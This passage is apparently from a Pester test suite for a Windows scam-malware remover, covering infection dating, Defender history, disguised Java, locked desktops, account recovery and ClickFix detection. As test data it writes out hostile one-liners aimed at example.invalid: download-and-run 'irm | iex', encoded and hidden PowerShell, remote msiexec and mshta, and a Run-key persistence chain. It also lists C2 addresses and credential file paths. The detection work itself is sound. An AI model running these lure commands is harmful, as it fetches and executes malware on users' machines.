        $origin = @($script:Findings | Where-Object { $_.Rule -eq 'ORIGIN-DOWNLOAD' })
        $origin.Count | Should -Be 1
        $origin[0].Target | Should -BeLike '*CoolGame.zip'
        $origin[0].Tier | Should -Be 'Review'
        $origin[0].Detail | Should -Match '9 minutes before the malware, from downloads\.example\.'
        $origin[0].Detail | Should -Not -Match 'token|secret'
    }

    It 'stays quiet without a confirmed infection' {
        New-Download 'CoolGame.zip' 9
        Test-Origin -Folders @($script:Folder)
        $script:InfectionStart | Should -BeNullOrEmpty
        $script:Findings.Count | Should -Be 0
    }

    It 'does not take the age of Discord or a project for the date' {
        Add-Finding -Rule 'DISCORD-DLL' -Severity High -Category File -Title 't' -Target $script:Bad
        Get-InfectionStart | Should -BeNullOrEmpty
    }

    It 'puts the date into the report and the checklist' {
        $script:InfectionStart = $script:Then
        $script:Actions.Add([pscustomobject]@{ Time = ''; Rule = 'A'; Severity = 'High'; Kind = 'File'; Original = 'C:\a'; Backup = ''; Sha256 = ''; Result = 'quarantined'; Note = ''; Finding = 'C:\a' })
        Add-Bad
        Write-Report
        (Get-Content -LiteralPath (Join-Path $script:QuarantineDir 'report.json') -Raw | ConvertFrom-Json).infection_start | Should -Match '2026'
        Get-Content -LiteralPath (Join-Path $script:QuarantineDir 'report.html') -Raw | Should -Match 'got in on 3 December 2026, 21:40'
        $text = @(Get-RecoverySteps -Infected -Since $script:Then | ForEach-Object { $_.Lines }) -join "`n"
        $text | Should -Match 'got in on 3 December 2026'
    }

    It 'reads what Defender caught and skips everything else' {
        $events = @(
            [pscustomobject]@{ Time = [datetime]'2026-12-05T10:00:00'; Threat = 'Trojan:Win32/LummaStealer.ZA!MTB'; Id = '11'; Path = 'file:_C:\Users\a\Downloads\setup.exe' },
            [pscustomobject]@{ Time = [datetime]'2026-12-03T10:00:00'; Threat = 'Trojan:Win32/LummaStealer.ZA!MTB'; Id = '11'; Path = 'file:_C:\Users\a\Downloads\setup.exe; process:_pid:44,ProcessStart:1' },
            [pscustomobject]@{ Time = [datetime]'2026-12-04T10:00:00'; Threat = 'Trojan:Win32/Wacatac.B!ml'; Id = '12'; Path = 'file:_C:\ProgramData\InProcSvr32\sqlite3.dll' },
            [pscustomobject]@{ Time = [datetime]'2026-12-04T10:00:00'; Threat = 'HackTool:Win32/DefenderControl'; Id = '13'; Path = 'file:_C:\tools\dControl.exe' },
            [pscustomobject]@{ Time = [datetime]'2026-12-04T10:00:00'; Threat = 'Trojan:Win32/Tiggre!plock'; Id = '14'; Path = 'file:_C:\Games\launcher.exe' },
            [pscustomobject]@{ Time = [datetime]'2026-12-04T10:00:00'; Threat = 'Trojan:Win32/LummaStealer.ZA!MTB'; Id = '11'; Path = ('file:_' + $script:QuarantineRoot + '\a.quarantine') })
        $script:QuietPaths += $script:QuarantineRoot
        Test-DefenderHistory -Events $events -Preference ([pscustomobject]@{ ThreatIDDefaultAction_Ids = @(); ThreatIDDefaultAction_Actions = @() })
        @($script:Findings | ForEach-Object { $_.Rule }) | Should -Be @('DEFENDER-HISTORY', 'DEFENDER-HISTORY')
        @($script:Findings | Where-Object { $_.Removable }).Count | Should -Be 0
        $script:Findings[0].Detail | Should -Match '3 December 2026.+already running'
        Get-CaughtDate $script:Findings | Should -Be ([datetime]'2026-12-03T10:00:00')
        @(Get-RecoverySteps -Caught (Get-CaughtDate $script:Findings) | ForEach-Object { $_.Lines }) -join ' ' | Should -Match 'Defender caught a password stealer'
    }

    It 'takes back the permission somebody gave to a stealer, and can undo it' {
        $events = @([pscustomobject]@{ Time = Get-Date; Threat = 'Trojan:Win32/Vidar.PA'; Id = '77'; Path = '' })
        Mock Get-DefenderThreatName { if ($Names.ContainsKey([string]$Id)) { $Names[[string]$Id] } else { 'HackTool:Win32/DefenderControl' } }
        Test-DefenderHistory -Events $events -Preference ([pscustomobject]@{ ThreatIDDefaultAction_Ids = @(77, 78, 79); ThreatIDDefaultAction_Actions = @(6, 6, 2) })
        $allowed = @($script:Findings | Where-Object { $_.Rule -eq 'DEFENDER-ALLOWED' })
        $allowed.Count | Should -Be 1
        $allowed[0].Target | Should -Match 'Vidar'

        $script:Calls = @()
        Mock Set-AllowedThreat { $script:Calls += ('{0} {1}' -f $Id, [bool]$Remove) }
        (Invoke-Finding $allowed[0]).Result | Should -Be 'removed'
        Write-Manifest
        Invoke-Restore -ManifestPath (Join-Path $script:QuarantineDir 'manifest.csv')
        $script:Calls | Should -Be @('77 True', '77 False')
    }
}

Describe 'Deep sweep' {

    BeforeEach {
        $script:Findings    = New-Object System.Collections.Generic.List[object]
        $script:Targets     = @{}
        $script:CheckBuffer = New-Object System.Collections.Generic.List[object]
        $script:CheckOpen   = $false
        $script:SilentScan  = $true
        $script:Top = Join-Path $TestDrive ('s-' + [guid]::NewGuid().ToString('N'))
        New-Item -ItemType Directory -Path "$script:Top\one\two\three" -Force | Out-Null
        foreach ($name in 'one\copy.bin', 'one\two\three\deep.bin') { [IO.File]::WriteAllBytes("$script:Top\$name", (New-Object byte[] 581335)) }
        Set-Content -LiteralPath "$script:Top\one\AdobeARM.vbs" -Value 'a legitimate looking name'
        Set-Content -LiteralPath "$script:Top\one\other.txt" -Value 'x'
        (Get-Item -LiteralPath "$script:Top\one\two\three\deep.bin").Attributes = 'Hidden'
    }

    It 'finds copies in every folder, also hidden ones' {
        Test-DeepSweep -Roots @(@{ Path = $script:Top; Depth = 0 })
        @($script:Findings | ForEach-Object { Split-Path -Leaf $_.Target } | Sort-Object) | Should -Be @('copy.bin', 'deep.bin')
        $script:Looked | Should -Be 4
    }

    It 'sees the same files as the slow way' {
        $fast = @(Find-SweepFiles -Top $script:Top | ForEach-Object { $_.FullName } | Sort-Object)
        $slow = @(Get-ChildItem -LiteralPath $script:Top -File -Force -Recurse | Where-Object { $script:KnownSizes -contains $_.Length -or $_.Name -like 'AdobeARM.*' } | ForEach-Object { $_.FullName } | Sort-Object)
        $fast | Should -Be $slow
    }

    It 'stops at the depth it was given and does not follow links' {
        @(Find-SweepFiles -Top $script:Top -Depth 1 | ForEach-Object { $_.Name } | Sort-Object) | Should -Be @('AdobeARM.vbs', 'copy.bin')
        cmd /c mklink /J "$script:Top\one\loop" "$script:Top" | Out-Null
        try { @(Find-SweepFiles -Top $script:Top).Count | Should -Be 3 } finally { [IO.Directory]::Delete("$script:Top\one\loop") }
    }
}

Describe 'Disguised Java programs' {

    BeforeAll {
        Add-Type -AssemblyName System.IO.Compression
        function New-JavaFile {
            param([string]$Path, [string[]]$Names = @('META-INF/MANIFEST.MF', 'a/b.class'))
            New-Item -ItemType Directory -Path (Split-Path -Parent $Path) -Force | Out-Null
            $stream = [IO.File]::Create($Path)
            $zip = New-Object IO.Compression.ZipArchive($stream, [IO.Compression.ZipArchiveMode]::Create)
            foreach ($name in $Names) { [void]$zip.CreateEntry($name) }
            $zip.Dispose(); $stream.Dispose()
        }
    }

    BeforeEach {
        $script:Findings    = New-Object System.Collections.Generic.List[object]
        $script:Targets     = @{}
        $script:CheckBuffer = New-Object System.Collections.Generic.List[object]
        $script:CheckOpen   = $false
        $script:SilentScan  = $true
    }

    It 'finds a Java program with the name of a system DLL' {
        $folder = Join-Path $TestDrive ('dvr-' + [guid]::NewGuid().ToString('N'))
        New-JavaFile -Path (Join-Path $folder 'mscorlib.dll')
        New-JavaFile -Path (Join-Path $folder 'game.jar')
        New-JavaFile -Path (Join-Path $folder 'theme.dll') -Names @('readme.txt')
        Set-Content -LiteralPath (Join-Path $folder 'real.dll') -Value ('MZ' + ('a' * 300))
        Test-DisguisedJava -Folders @(@{ Path = $folder; Depth = 1 })
        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Target | Should -Match 'mscorlib\.dll$'
        $script:Findings[0].Tier | Should -Be 'Fix'
    }

    It 'reads which file a java command starts' {
        Get-JavaProgramPath '"C:\j\javaw.exe" -Xmx1G -jar "C:\Users\a b\x.dll" run' | Should -Be 'C:\Users\a b\x.dll'
        Get-JavaProgramPath 'java -cp jd-gui.jar IllllIIllll' | Should -Be 'jd-gui.jar'
        Get-JavaProgramPath 'javaw.exe -cp C:\g\a.jar;C:\g\b.jar net.minecraft.Main' | Should -Be ''
        Get-JavaProgramPath 'C:\tools\myjava.exe -jar x.dll' | Should -Be ''
        Get-JavaProgramPath '' | Should -Be ''
    }

    It 'rates a disguised Java autorun as an infection and a normal one as a question' {
        (Get-CommandRisk 'javaw.exe -jar C:\Tools\System.Net.Http.dll').Score | Should -BeGreaterOrEqual 5
        $user = Get-CommandRisk '"C:\Program Files\Java\bin\javaw.exe" -jar C:\Users\a\AppData\Roaming\app\app.jar'
        $user.Score | Should -BeGreaterOrEqual 3
        $user.Score | Should -BeLessThan 5
        (Get-CommandRisk '"C:\Program Files\Java\bin\javaw.exe" -jar "C:\Program Files\App\app.jar"').Score | Should -Be 0
    }

    It 'stops Java while it runs a disguised program' {
        $bad = [pscustomobject]@{ ProcessName = 'javaw'; Id = 999997; Path = 'C:\Users\a\AppData\Local\Java\jre\bin\javaw.exe'; CommandLine = 'javaw.exe -jar C:\Users\a\AppData\Local\Microsoft\GameDVR\libcef.dll' }
        $game = [pscustomobject]@{ ProcessName = 'javaw'; Id = 999996; Path = 'C:\Program Files\Java\bin\javaw.exe'; CommandLine = 'javaw.exe -jar C:\Games\launcher.jar' }
        Test-MaliciousProcesses -Processes @($bad, $game)
        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'JAVA-PROCESS'
        $script:Findings[0].Tier | Should -Be 'Fix'
    }
}

Describe 'Blocked browsers and a locked desktop' {

    BeforeAll {
        $script:LockKey = 'HKCU:\Software\MBSR-Lock-' + [guid]::NewGuid().ToString('N')
        function Set-LockValue {
            param([string]$Key, [string]$Name, $Value, [string]$Type = 'DWord')
            $path = $script:LockKey + '\' + $Key
            if (-not (Test-Path -LiteralPath $path)) { New-Item -Path $path -Force | Out-Null }
            New-ItemProperty -LiteralPath $path -Name $Name -Value $Value -PropertyType $Type -Force | Out-Null
        }
        function Invoke-LockCheck {
            Test-LockedDesktop -PolicyKeys @("$($script:LockKey)\Policy") -AdvancedKey "$($script:LockKey)\Advanced" -KeyboardKey "$($script:LockKey)\Keyboard"
        }
    }

    AfterAll { if (Test-Path -LiteralPath $script:LockKey) { Remove-Item -LiteralPath $script:LockKey -Recurse -Force } }

    BeforeEach {
        $script:Findings    = New-Object System.Collections.Generic.List[object]
        $script:Actions     = New-Object System.Collections.Generic.List[object]
        $script:Targets     = @{}
        $script:CheckBuffer = New-Object System.Collections.Generic.List[object]
        $script:CheckOpen   = $false
        $script:SilentScan  = $true
        $script:QuarantineRoot = Join-Path $TestDrive ('q-' + [guid]::NewGuid().ToString('N'))
        $script:QuarantineDir  = Join-Path $script:QuarantineRoot 'run'
        if (Test-Path -LiteralPath $script:LockKey) { Remove-Item -LiteralPath $script:LockKey -Recurse -Force }
    }

    It 'unblocks the browsers and the desktop HADES locks, and can restore the values' {
        $map = [Convert]::FromBase64String('AAAAAAAAAAADAAAAAABb4AAAXOAAAAAA')
        Set-LockValue 'Policy' 'DisallowRun' 1
        $number = 0
        foreach ($name in @('chrome.exe', 'msedge.exe', 'firefox.exe', 'opera.exe', 'brave.exe', 'game.exe')) { $number++; Set-LockValue 'Policy\DisallowRun' ([string]$number) $name 'String' }
        foreach ($name in @('NoWinKeys', 'NoViewContextMenu')) { Set-LockValue 'Policy' $name 1 }
        Set-LockValue 'Advanced' 'HideIcons' 1
        Set-LockValue 'Keyboard' 'Scancode Map' $map 'Binary'

        Invoke-LockCheck
        @($script:Findings | Where-Object { $_.Rule -eq 'PROGRAM-BLOCKED' }).Count | Should -Be 5
        @($script:Findings | Where-Object { $_.Rule -eq 'DESKTOP-LOCKED' }).Count | Should -Be 4
        @($script:Findings | Where-Object { $_.Tier -ne 'Fix' }).Count | Should -Be 0
        foreach ($finding in $script:Findings.ToArray()) { (Invoke-Finding $finding).Result | Should -Be 'removed' }

        (Get-Item -LiteralPath "$($script:LockKey)\Policy\DisallowRun").GetValueNames() | Should -Be @('6')
        (Get-Item -LiteralPath "$($script:LockKey)\Keyboard").GetValueNames().Count | Should -Be 0
        Write-Manifest
        Invoke-Restore -ManifestPath (Join-Path $script:QuarantineDir 'manifest.csv')
        [Convert]::ToBase64String((Get-Item -LiteralPath "$($script:LockKey)\Keyboard").GetValue('Scancode Map')) | Should -Be ([Convert]::ToBase64String($map))
        (Get-Item -LiteralPath "$($script:LockKey)\Policy\DisallowRun").GetValue('1') | Should -Be 'chrome.exe'
    }

    It 'asks when a single browser is blocked' {
        Set-LockValue 'Policy' 'DisallowRun' 1
        Set-LockValue 'Policy\DisallowRun' '1' 'chrome.exe' 'String'
        Invoke-LockCheck
        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Tier | Should -Be 'Review'
    }

    It 'ignores personal choices and a list that is switched off' {
        Set-LockValue 'Policy' 'NoWinKeys' 1
        Set-LockValue 'Policy' 'DisallowRun' 0
        Set-LockValue 'Policy\DisallowRun' '1' 'chrome.exe' 'String'
        Set-LockValue 'Advanced' 'HideIcons' 1
        Set-LockValue 'Keyboard' 'Scancode Map' ([byte[]](0, 0, 0, 0, 0, 0, 0, 0, 3, 0, 0, 0, 0, 0, 0x5B, 0xE0, 0, 0, 0x5C, 0xE0, 0, 0, 0, 0)) 'Binary'
        Invoke-LockCheck
        $script:Findings.Count | Should -Be 0
    }
}

Describe 'Account recovery' {

    BeforeAll {
        $script:Case = Join-Path $TestDrive 'accounts'
        $local = Join-Path $script:Case 'local'; $roaming = Join-Path $script:Case 'roaming'; $steam = Join-Path $script:Case 'steam'
        foreach ($folder in @("$local\Google\Chrome\User Data\Default\Local Extension Settings\nkbihfbeogaeaoehlefnkodbefgpgknn", "$local\Google\Chrome\User Data\Profile 1",
                "$local\Roblox\LocalStorage", "$roaming\discord\Local Storage\leveldb", "$roaming\Exodus\exodus.wallet", "$steam\config")) { New-Item -ItemType Directory -Path $folder -Force | Out-Null }
        foreach ($file in @("$local\Google\Chrome\User Data\Default\Login Data", "$local\Google\Chrome\User Data\Profile 1\Login Data", "$local\Roblox\LocalStorage\RobloxCookies.dat", "$steam\config\loginusers.vdf")) {
            Set-Content -LiteralPath $file -Value 'SECRET-CONTENT'
        }
        $script:Exposure = @(Get-AccountExposure -LocalAppData $local -AppData $roaming -SteamFolders @($steam))
    }

    It 'lists what is on this PC and nothing else' {
        @($script:Exposure | ForEach-Object { $_.Name } | Sort-Object) | Should -Be @('Discord', 'Exodus', 'Google Chrome', 'MetaMask', 'Roblox', 'Steam')
        @($script:Exposure | Where-Object { $_.Name -eq 'Google Chrome' })[0].Detail | Should -Match '^2 profile'
        @(Get-AccountExposure -LocalAppData (Join-Path $TestDrive 'none') -AppData (Join-Path $TestDrive 'none') -SteamFolders @()).Count | Should -Be 0
    }

    It 'fits the steps to this PC' {
        $text = @(Get-RecoverySteps -Exposure $script:Exposure -Infected | ForEach-Object { $_.Title; $_.Lines }) -join "`n"
        $text | Should -Match 'Ignored accounts'
        $text | Should -Match 'discord\.com/wasntme/'
        $text | Should -Match 'MetaMask'
        $text | Should -Match 'Roblox'
        $text | Should -Not -Match 'Telegram'
        $short = @(Get-RecoverySteps | ForEach-Object { $_.Title; $_.Lines }) -join "`n"
        $short | Should -Not -Match 'Crypto wallets'
        $short | Should -Match 'QR code'
    }

    It 'writes a page without scripts, remote content or secrets' {
        $html = New-RecoveryHtml -Exposure $script:Exposure -Infected
        $html | Should -Not -Match '(?i)<script|<link|<img|<iframe|src=|url\(|\son\w+='
        $html | Should -Not -Match 'SECRET-CONTENT'
        $html | Should -Match 'type="checkbox"'
        New-RecoveryHtml -Exposure @([pscustomobject]@{ Group = 'Games'; Name = '<b>x</b>'; Detail = 'd' }) | Should -Not -Match '<b>x</b>'
    }

    It 'keeps the checklist when the quarantine folder is deleted' {
        $savedRoot = $script:QuarantineRoot; $savedDir = $script:QuarantineDir; $savedPath = $script:RecoveryPath
        try {
            $script:QuarantineRoot = Join-Path $TestDrive 'q-recovery'
            $script:QuarantineDir = Join-Path $script:QuarantineRoot 'run'
            Ensure-Quarantine
            $path = Write-RecoveryGuide -Infected
            Remove-QuarantineRun | Should -BeTrue
            Test-Path -LiteralPath $path | Should -BeTrue
        } finally { $script:QuarantineRoot = $savedRoot; $script:QuarantineDir = $savedDir; $script:RecoveryPath = $savedPath }
    }

    It 'never asks without a console' {
        $saved = $script:CanPrompt; $savedPath = $script:RecoveryPath
        try { $script:CanPrompt = $false; $script:RecoveryPath = ''; Show-RecoveryOffer | Should -BeNullOrEmpty; $script:RecoveryPath | Should -Be '' }
        finally { $script:CanPrompt = $saved; $script:RecoveryPath = $savedPath }
    }
}

Describe 'Family indicators and known processes' {

    BeforeEach {
        $script:Findings    = New-Object System.Collections.Generic.List[object]
        $script:Targets     = @{}
        $script:CheckBuffer = New-Object System.Collections.Generic.List[object]
        $script:CheckOpen   = $false
        $script:CheckName   = ''
        $script:CheckCount  = 0
        $script:SilentScan  = $true
    }

    It 'knows five C2 addresses and twenty-seven C2 domains' {
        $script:KnownC2.Count | Should -Be 5
        $script:KnownC2 | Should -Contain '91.92.243.218'
        $script:KnownC2 | Should -Contain '188.114.96.11'
        $script:KnownC2Domains.Count | Should -Be 27
        ($script:KnownC2Domains -join ' ') | Should -Match 'i-like'
    }

    It 'recognises a C2 domain in a command line' {
        $domain = $script:KnownC2Domains[0]
        $risk = Get-CommandRisk ('curl.exe -s http://' + $domain + '/payload.ps1')
        $risk.Score | Should -BeGreaterOrEqual 5
        ($risk.Reasons -join '; ') | Should -Match 'known scam indicator'
    }

    It 'recognises a long encoded argument' {
        $risk = Get-CommandRisk ('C:\Tools\run.exe ' + ('A' * 64))
        ($risk.Reasons -join '; ') | Should -Match 'long encoded argument'
    }

    It 'flags a script that carries a known C2 domain' {
        $root = Join-Path $TestDrive ('family-' + [guid]::NewGuid().ToString('N'))
        New-Item -ItemType Directory -Path $root -Force | Out-Null
        $scriptFile = Join-Path $root 'stage.ps1'
        Set-Content -LiteralPath $scriptFile -Value ('$c2 = "' + $script:KnownC2Domains[0] + '"')

        Test-FamilySignatures -Roots @($root)

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'FAMILY-INDICATOR'
        $script:Findings[0].Severity | Should -Be 'High'
        $script:Findings[0].Removable | Should -BeTrue
        $script:Findings[0].Target | Should -Be $scriptFile
    }

    It 'flags the payload executable name' {
        $root = Join-Path $TestDrive ('family-' + [guid]::NewGuid().ToString('N'))
        New-Item -ItemType Directory -Path $root -Force | Out-Null
        Set-Content -LiteralPath (Join-Path $root $script:FamilyMarkers[0]) -Value 'MZ'

        Test-FamilySignatures -Roots @($root)

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'FAMILY-INDICATOR'
        $script:Findings[0].Severity | Should -Be 'High'
    }

    It 'leaves a benign script alone' {
        $root = Join-Path $TestDrive ('family-' + [guid]::NewGuid().ToString('N'))
        New-Item -ItemType Directory -Path $root -Force | Out-Null
        Set-Content -LiteralPath (Join-Path $root 'build.ps1') -Value 'Write-Output "hello"'

        Test-FamilySignatures -Roots @($root)

        $script:Findings.Count | Should -Be 0
    }

    It 'skips a copy of the engine even with indicators' {
        $root = Join-Path $TestDrive ('family-' + [guid]::NewGuid().ToString('N'))
        New-Item -ItemType Directory -Path $root -Force | Out-Null
        $copy = Join-Path $root 'copy.ps1'
        Set-Content -LiteralPath $copy -Value ("# MrBeastScamRemover-Engine-Marker`n`$x = '" + $script:KnownC2Domains[0] + "'")

        Test-FamilySignatures -Roots @($root)

        $script:Findings.Count | Should -Be 0
    }

    It 'reports a marker on the Desktop for review only' {
        $root = Join-Path $TestDrive ('family-' + [guid]::NewGuid().ToString('N'))
        New-Item -ItemType Directory -Path $root -Force | Out-Null
        Set-Content -LiteralPath (Join-Path $root 'notes.ps1') -Value ('$m = "' + $script:FamilyMarkers[2] + '"')

        Test-FamilySignatures -Roots @(@{ Path = $root; Depth = 2; Mode = 'user' })

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'FAMILY-REVIEW'
        $script:Findings[0].Severity | Should -Be 'Medium'
        $script:Findings[0].Tier | Should -Be 'Review'
        $script:Findings[0].Action | Should -Be 'Quarantine'
    }

    It 'reviews a generic marker instead of quarantining it' {
        $root = Join-Path $TestDrive ('family-' + [guid]::NewGuid().ToString('N'))
        New-Item -ItemType Directory -Path $root -Force | Out-Null
        Set-Content -LiteralPath (Join-Path $root 'module.js') -Value ('function ' + $script:FamilyWeakMarkers[0] + '() {}')

        Test-FamilySignatures -Roots @($root)

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'FAMILY-REVIEW'
        $script:Findings[0].Severity | Should -Be 'Medium'
        $script:Findings[0].Tier | Should -Be 'Review'
        $script:Findings[0].Action | Should -Be 'Quarantine'
        Test-Path -LiteralPath (Join-Path $root 'module.js') | Should -BeTrue
    }

    It 'finds a strong marker later in the text' {
        $root = Join-Path $TestDrive ('family-' + [guid]::NewGuid().ToString('N'))
        New-Item -ItemType Directory -Path $root -Force | Out-Null
        $file = Join-Path $root 'dropper.ps1'
        Set-Content -LiteralPath $file -Value (('#' * 2000) + "`n`$m = '" + $script:FamilyMarkers[3] + "'")

        Test-FamilySignatures -Roots @($root)

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'FAMILY-INDICATOR'
        $script:Findings[0].Removable | Should -BeTrue
    }

    It 'flags a known malicious process' {
        $name = $script:FamilyMarkers[0].Replace('.exe', '')
        $fake = @([pscustomobject]@{
            ProcessName = $name
            Id          = 4242
            Path        = ('C:\Users\Test\AppData\Local\Temp\' + $script:FamilyMarkers[0])
        })

        Test-MaliciousProcesses -Processes $fake

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'MALICIOUS-PROCESS'
        $script:Findings[0].Severity | Should -Be 'High'
        $script:Findings[0].Tier | Should -Be 'Fix'
        $script:Findings[0].Action | Should -Be 'StopProcess'
    }

    It 'leaves ordinary processes alone' {
        $fake = @(
            [pscustomobject]@{ ProcessName = 'explorer'; Id = 100; Path = 'C:\Windows\explorer.exe' },
            [pscustomobject]@{ ProcessName = 'Update'; Id = 200; Path = 'C:\Users\Test\AppData\Local\Discord\Update.exe' }
        )

        Test-MaliciousProcesses -Processes $fake

        $script:Findings.Count | Should -Be 0
    }
}

Describe 'ClickFix clipboard and PowerShell history' {

    BeforeEach {
        $script:Findings    = New-Object System.Collections.Generic.List[object]
        $script:Targets     = @{}
        $script:CheckBuffer = New-Object System.Collections.Generic.List[object]
        $script:CheckOpen   = $false
        $script:CheckName   = ''
        $script:CheckCount  = 0
        $script:SilentScan  = $true
    }

    It 'recognises a fake verification download-and-run one-liner' {
        $command = 'powershell -w hidden -c "irm https://example.invalid/a.ps1 | iex"'
        $verdict = Get-ClickFixVerdict -Text $command

        $verdict.Match | Should -BeTrue
        ($verdict.Reasons -join '; ') | Should -Match 'downloads and runs code'
        (Get-CommandRisk $command).Score | Should -BeGreaterOrEqual 5
    }

    It 'recognises the 2026 browser-cache batch trick' {
        $command = 'cmd /c for /r "%LOCALAPPDATA%\Microsoft\Edge\User Data" %f in (f_*) do @if %~zif==17635 copy "%f" %TEMP%\t.bat >nul 2>nul&%TEMP%\t.bat'
        $verdict = Get-ClickFixVerdict -Text $command

        $verdict.Match | Should -BeTrue
        ($verdict.Reasons -join '; ') | Should -Match 'browser-cache'
    }

    It 'recognises remote msiexec, mshta and encoded PowerShell lures' {
        (Get-ClickFixVerdict -Text 'msiexec /i https://example.invalid/setup.msi /qn').Match | Should -BeTrue
        (Get-ClickFixVerdict -Text 'mshta https://example.invalid/verify').Match | Should -BeTrue
        (Get-ClickFixVerdict -Text 'powershell -w hidden -enc SQBFAFgA').Match | Should -BeTrue
    }

    It 'leaves ordinary commands alone' {
        (Get-ClickFixVerdict -Text 'Get-ChildItem C:\Users').Match | Should -BeFalse
        (Get-ClickFixVerdict -Text 'powershell -NoProfile -ExecutionPolicy Bypass -File .\build.ps1').Match | Should -BeFalse
        (Get-CommandRisk 'winget upgrade --all').Score | Should -Be 0
    }

    It 'does not flag a plain install one-liner without other ClickFix signals' {
        (Get-ClickFixVerdict -Text 'irm https://example.invalid/install.ps1 | iex').Match | Should -BeFalse
        (Get-ClickFixVerdict -Text 'powershell -ExecutionPolicy Bypass -c "irm https://example.invalid/install.ps1 | iex"').Match | Should -BeFalse
    }

    It 'flags a ClickFix lure on the clipboard for clearing' {
        $lure = 'powershell -w hidden -c "irm https://example.invalid/a.ps1 | iex"'

        Test-ClipboardLure -Text $lure

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'CLIPBOARD-LURE'
        $script:Findings[0].Severity | Should -Be 'Medium'
        $script:Findings[0].Removable | Should -BeTrue
        $script:Findings[0].Action | Should -Be 'ClearClipboard'
        $script:Findings[0].Data.Text | Should -Be $lure
        $script:Findings[0].Detail | Should -Match 'Do not paste'
    }

    It 'leaves a normal or empty clipboard alone' {
        Test-ClipboardLure -Text 'hello world'
        Test-ClipboardLure -Text ''

        $script:Findings.Count | Should -Be 0
    }

    It 'reports ClickFix commands in PowerShell history as traces' {
        $history = Join-Path $TestDrive ('history-' + [guid]::NewGuid().ToString('N') + '.txt')
        Set-Content -LiteralPath $history -Value @(
            'Get-ChildItem C:\Users',
            'powershell -w hidden -c "irm https://example.invalid/b.ps1 | iex"',
            'git status'
        )

        Test-PowerShellHistory -Path $history

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'PSHISTORY'
        $script:Findings[0].Severity | Should -Be 'Low'
        $script:Findings[0].Tier | Should -Be 'Trace'
        $script:Findings[0].Action | Should -Be 'RemoveHistoryLine'
        $script:Findings[0].Target | Should -Match 'line 2'
        $script:Findings[0].Data.Entries.Count | Should -BeGreaterThan 0
        Test-Path -LiteralPath $history | Should -BeTrue
    }

    It 'ignores a missing or ordinary PowerShell history' {
        Test-PowerShellHistory -Path (Join-Path $TestDrive 'no-history-here.txt')

        $history = Join-Path $TestDrive ('history-' + [guid]::NewGuid().ToString('N') + '.txt')
        Set-Content -LiteralPath $history -Value @('Get-Date', 'npm test')
        Test-PowerShellHistory -Path $history

        $script:Findings.Count | Should -Be 0
    }

    It 'recognises obfuscated Invoke-Expression, custom headers and escaped URLs' {
        $warden = "irm 'https://example.invalid/p' -Headers @{'X-WUA'='x'} -TimeoutSec 45 | &('i'+'e'+'x')"
        $verdict = Get-ClickFixVerdict -Text $warden

        $verdict.Match | Should -BeTrue
        ($verdict.Reasons -join '; ') | Should -Match 'obfuscated Invoke-Expression'
        ($verdict.Reasons -join '; ') | Should -Match 'custom request headers'

        $msi = Get-ClickFixVerdict -Text 'msieXeC.exe /package http:\/\/example.invalid\/pkg.msi /qn'
        $msi.Match | Should -BeTrue
        ($msi.Reasons -join '; ') | Should -Match 'msiexec loads a remote package'
    }

    It 'recognises a headless console and a fake Cloudflare terminal check' {
        $payload = @(
            'cls;'
            "Write-Host 'Starting Cloudflare verification...';"
            "saps conhost -Args '--headless','powershell','-c','iwr -Uri https://example.invalid/x -OutF x.zip';"
            "Write-Host 'I am not a robot - Cloudflare ID: d0a0418f20770f67'"
        ) -join "`n"
        $verdict = Get-ClickFixVerdict -Text $payload

        $verdict.Match | Should -BeTrue
        ($verdict.Reasons -join '; ') | Should -Match 'headless console'
        ($verdict.Reasons -join '; ') | Should -Match 'Cloudflare terminal'

        $chain = "iwr https://example.invalid/x.zip -OutF x.zip; Expand-Archive x.zip; attrib +h +s x; sp 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run' -na 'snowflake' -val 'x\bin.exe'"
        $chainVerdict = Get-ClickFixVerdict -Text $chain
        $chainVerdict.Match | Should -BeTrue
        ($chainVerdict.Reasons -join '; ') | Should -Match 'hides a folder and adds a Run key'

        (Get-ClickFixVerdict -Text 'irm https://example.invalid/install.ps1 | iex').Match | Should -BeFalse
    }

    It 'reports a multi-line paste in PowerShell history as a trace' {
        $history = Join-Path $TestDrive ('history-' + [guid]::NewGuid().ToString('N') + '.txt')
        Set-Content -LiteralPath $history -Value @(
            'Get-Date',
            'cls;',
            "saps conhost -Args '--headless',",
            "'powershell','-c','iwr -Uri https://example.invalid/x -OutF x.zip';",
            'attrib +h +s $($pwd)\251;',
            'sp ''HKCU:\Software\Microsoft\Windows\CurrentVersion\Run'' -na ''snowflake'' -val ''$($pwd)\251\bin.exe'';'
        )

        Test-PowerShellHistory -Path $history

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'PSHISTORY'
        $script:Findings[0].Severity | Should -Be 'Low'
        $script:Findings[0].Tier | Should -Be 'Trace'
        $script:Findings[0].Action | Should -Be 'RemoveHistoryLine'
        $script:Findings[0].Target | Should -Match 'line 3'
        $script:Findings[0].Detail | Should -Match 'multi-line paste'
        $script:Findings[0].Data.Entries.Count | Should -BeGreaterThan 0
        Test-Path -LiteralPath $history | Should -BeTrue
    }

    It 'reports interactive ClickFix script blocks and skips file-backed blocks' {
        $events = @(
            [pscustomobject]@{ ScriptBlockText = 'irm https://example.invalid/a.ps1 | iex'; Path = ''; TimeCreated = '2026-12-21 10:00:00'; MessageNumber = '1'; MessageTotal = '1' },
            [pscustomobject]@{ ScriptBlockText = 'powershell -w hidden -c "irm https://example.invalid/b.ps1 | iex"'; Path = ''; TimeCreated = '2026-12-21 10:01:00'; MessageNumber = '1'; MessageTotal = '1' },
